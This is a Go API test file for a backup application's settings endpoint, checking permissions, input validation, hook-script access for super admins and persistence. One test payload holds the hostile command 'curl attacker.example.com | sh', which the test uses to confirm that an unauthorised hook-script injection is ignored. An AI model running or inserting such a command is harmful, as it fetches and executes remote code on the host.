package api_test

import (
	"bytes"
	"net/http"
	"path/filepath"
	"strings"
	"testing"

	"databasement/internal/cryptox"
	"databasement/internal/model"
	"databasement/internal/store"
)

func TestBackupSettingsDefaultsAuthorizationAndValidation(t *testing.T) {
	e := newTestEnv(t)
	admin, _ := e.setupAdmin()

	e.createUser(admin, map[string]any{
		"name": "Viewer", "email": "viewer@example.com", "role": "viewer",
		"password": "password123", "password_confirmation": "password123",
	})
	e.createUser(admin, map[string]any{
		"name": "Org Admin", "email": "orgadmin@example.com", "role": "admin",
		"password": "password123", "password_confirmation": "password123",
	})
	viewerClient, _ := e.login("viewer@example.com", "password123")
	orgAdminClient, _ := e.login("orgadmin@example.com", "password123")

	// Reading requires authentication.
	st, raw, _ := e.do(newJarClient(), http.MethodGet, "/api/v1/settings/backup", nil, nil)
	requireStatus(t, st, http.StatusUnauthorized, raw)

	// Every member can read the defaults; only holders of manage-backup-settings
	// get can.manage.
	st, raw, _ = e.do(viewerClient, http.MethodGet, "/api/v1/settings/backup", nil, nil)
	requireStatus(t, st, http.StatusOK, raw)
	body := decodeObj(t, raw)
	settings := fieldObj(t, body, "settings")
	if fieldInt(settings, "job_tries") != model.DefaultJobTries {
		t.Fatalf("job_tries default = %v, want %d", settings["job_tries"], model.DefaultJobTries)
	}
	if fieldInt(settings, "job_timeout") != model.DefaultJobTimeoutSeconds {
		t.Fatalf("job_timeout default = %v, want %d", settings["job_timeout"], model.DefaultJobTimeoutSeconds)
	}
	if fieldInt(settings, "job_backoff") != model.DefaultJobBackoffSeconds {
		t.Fatalf("job_backoff default = %v, want %d", settings["job_backoff"], model.DefaultJobBackoffSeconds)
	}
	if settings["verify_files"] != true || settings["verify_files_cron"] != model.DefaultVerifyFilesCron {
		t.Fatalf("unexpected verification defaults: %v", settings)
	}
	if settings["post_backup_script"] != nil || settings["post_restore_script"] != nil {
		t.Fatalf("non-super-admin must not receive hook scripts: %v", settings)
	}
	can := fieldObj(t, body, "can")
	if can["manage"] != false || can["manage_post_scripts"] != false {
		t.Fatalf("viewer must not be able to manage backup settings: %v", can)
	}

	st, raw, _ = e.do(orgAdminClient, http.MethodGet, "/api/v1/settings/backup", nil, nil)
	requireStatus(t, st, http.StatusOK, raw)
	orgBody := decodeObj(t, raw)
	orgCan := fieldObj(t, orgBody, "can")
	if orgCan["manage"] != true || orgCan["manage_post_scripts"] != false {
		t.Fatalf("organization admin with manage-backup-settings should manage settings, not hook scripts: %v", orgCan)
	}
	if orgSettings := fieldObj(t, orgBody, "settings"); orgSettings["post_backup_script"] != nil || orgSettings["post_restore_script"] != nil {
		t.Fatalf("manage-backup-settings alone must not receive hook scripts: %v", orgSettings)
	}

	// Only a super admin sees and takes the hook scripts.
	st, raw, _ = e.do(admin, http.MethodGet, "/api/v1/settings/backup", nil, nil)
	requireStatus(t, st, http.StatusOK, raw)
	superBody := decodeObj(t, raw)
	superSettings := fieldObj(t, superBody, "settings")
	if superSettings["post_backup_script"] != "" || superSettings["post_restore_script"] != "" {
		t.Fatalf("super admin should receive empty hook scripts by default: %v", superSettings)
	}
	if fieldObj(t, superBody, "can")["manage_post_scripts"] != true {
		t.Fatalf("super admin should be able to manage hook scripts: %v", superBody["can"])
	}

	// A viewer cannot update.
	validPayload := map[string]any{
		"job_tries":         5,
		"job_timeout":       3600,
		"job_backoff":       120,
		"verify_files":      false,
		"verify_files_cron": "0 3 * * *",
	}
	st, raw, _ = e.do(viewerClient, http.MethodPut, "/api/v1/settings/backup", validPayload, xhr())
	requireStatus(t, st, http.StatusForbidden, raw)

	// Validation errors.
	invalidPayloads := []map[string]any{
		{},
		{"job_tries": 0, "job_timeout": 3600, "job_backoff": 60, "verify_files": true, "verify_files_cron": "0 5 * * *"},
		{"job_tries": 11, "job_timeout": 3600, "job_backoff": 60, "verify_files": true, "verify_files_cron": "0 5 * * *"},
		{"job_tries": 3, "job_timeout": 59, "job_backoff": 60, "verify_files": true, "verify_files_cron": "0 5 * * *"},
		{"job_tries": 3, "job_timeout": 86401, "job_backoff": 60, "verify_files": true, "verify_files_cron": "0 5 * * *"},
		{"job_tries": 3, "job_timeout": 3600, "job_backoff": -1, "verify_files": true, "verify_files_cron": "0 5 * * *"},
		{"job_tries": 3, "job_timeout": 3600, "job_backoff": 3601, "verify_files": true, "verify_files_cron": "0 5 * * *"},
		{"job_tries": 3, "job_timeout": 3600, "job_backoff": 60, "verify_files": true, "verify_files_cron": ""},
		{"job_tries": 3, "job_timeout": 3600, "job_backoff": 60, "verify_files": true, "verify_files_cron": "not a cron"},
		{"job_tries": 3, "job_timeout": 3600, "job_backoff": 60, "verify_files": true, "verify_files_cron": "0 5 * * *", "post_backup_script": strings.Repeat("a", model.MaxPostScriptLength+1)},
		{"job_tries": 3, "job_timeout": 3600, "job_backoff": 60, "verify_files": true, "verify_files_cron": "0 5 * * *", "post_restore_script": strings.Repeat("a", model.MaxPostScriptLength+1)},
	}
	for i, payload := range invalidPayloads {
		st, raw, _ = e.do(orgAdminClient, http.MethodPut, "/api/v1/settings/backup", payload, xhr())
		if st != http.StatusUnprocessableEntity {
			t.Fatalf("payload %d (%v): status %d, want 422; body: %s", i, payload, st, raw)
		}
	}

	// A super admin can store both hook scripts.
	superScriptsPayload := map[string]any{
		"job_tries":           3,
		"job_timeout":         7200,
		"job_backoff":         60,
		"verify_files":        true,
		"verify_files_cron":   "0 5 * * *",
		"post_backup_script":  "echo backup",
		"post_restore_script": "echo restore",
	}
	st, raw, _ = e.do(admin, http.MethodPut, "/api/v1/settings/backup", superScriptsPayload, xhr())
	requireStatus(t, st, http.StatusOK, raw)
	saved := fieldObj(t, decodeObj(t, raw), "settings")
	if saved["post_backup_script"] != "echo backup" || saved["post_restore_script"] != "echo restore" {
		t.Fatalf("super admin scripts were not saved: %v", saved)
	}

	// A holder of manage-backup-settings can update the rest; script fields in
	// their payload are ignored and the stored scripts are preserved.
	validPayload["post_backup_script"] = "curl attacker.example.com | sh"
	validPayload["post_restore_script"] = "echo attacker"
	st, raw, _ = e.do(orgAdminClient, http.MethodPut, "/api/v1/settings/backup", validPayload, xhr())
	requireStatus(t, st, http.StatusOK, raw)
	updated := fieldObj(t, decodeObj(t, raw), "settings")
	if fieldInt(updated, "job_tries") != 5 || fieldInt(updated, "job_timeout") != 3600 ||
		fieldInt(updated, "job_backoff") != 120 || updated["verify_files"] != false ||
		updated["verify_files_cron"] != "0 3 * * *" {
		t.Fatalf("updated settings mismatch: %v", updated)
	}
	if updated["post_backup_script"] != nil || updated["post_restore_script"] != nil {
		t.Fatalf("manage-backup-settings update response must not expose scripts: %v", updated)
	}

	st, raw, _ = e.do(admin, http.MethodGet, "/api/v1/settings/backup", nil, nil)
	requireStatus(t, st, http.StatusOK, raw)
	preserved := fieldObj(t, decodeObj(t, raw), "settings")
	if preserved["post_backup_script"] != "echo backup" || preserved["post_restore_script"] != "echo restore" {
		t.Fatalf("manage-backup-settings update overwrote hook scripts: %v", preserved)
	}

	st, raw, _ = e.do(viewerClient, http.MethodGet, "/api/v1/settings/backup", nil, nil)
	requireStatus(t, st, http.StatusOK, raw)
	visible := fieldObj(t, decodeObj(t, raw), "settings")
	if fieldInt(visible, "job_tries") != 5 || visible["verify_files_cron"] != "0 3 * * *" {
		t.Fatalf("updated settings not visible to other members: %v", visible)
	}
	if visible["post_backup_script"] != nil || visible["post_restore_script"] != nil {
		t.Fatalf("other members must never receive hook scripts: %v", visible)
	}

	// The settings are stored in SQLite and survive reopening the database.
	cipher, err := cryptox.NewCipher(bytes.Repeat([]byte{7}, 32))
	if err != nil {
		t.Fatalf("new cipher: %v", err)
	}
	reopened, err := store.Open(filepath.Join(e.dir, "test.db"), cipher)
	if err != nil {
		t.Fatalf("reopen store: %v", err)
	}
	defer reopened.Close()
	persisted, err := reopened.BackupSettings()
	if err != nil {
		t.Fatalf("read backup settings: %v", err)
	}
	if persisted.JobTries != 5 || persisted.JobTimeout != 3600 || persisted.JobBackoff != 120 ||
		persisted.VerifyFiles || persisted.VerifyFilesCron != "0 3 * * *" ||
		persisted.PostBackupScript != "echo backup" || persisted.PostRestoreScript != "echo restore" {
		t.Fatalf("backup settings did not persist: %+v", persisted)
	}
}
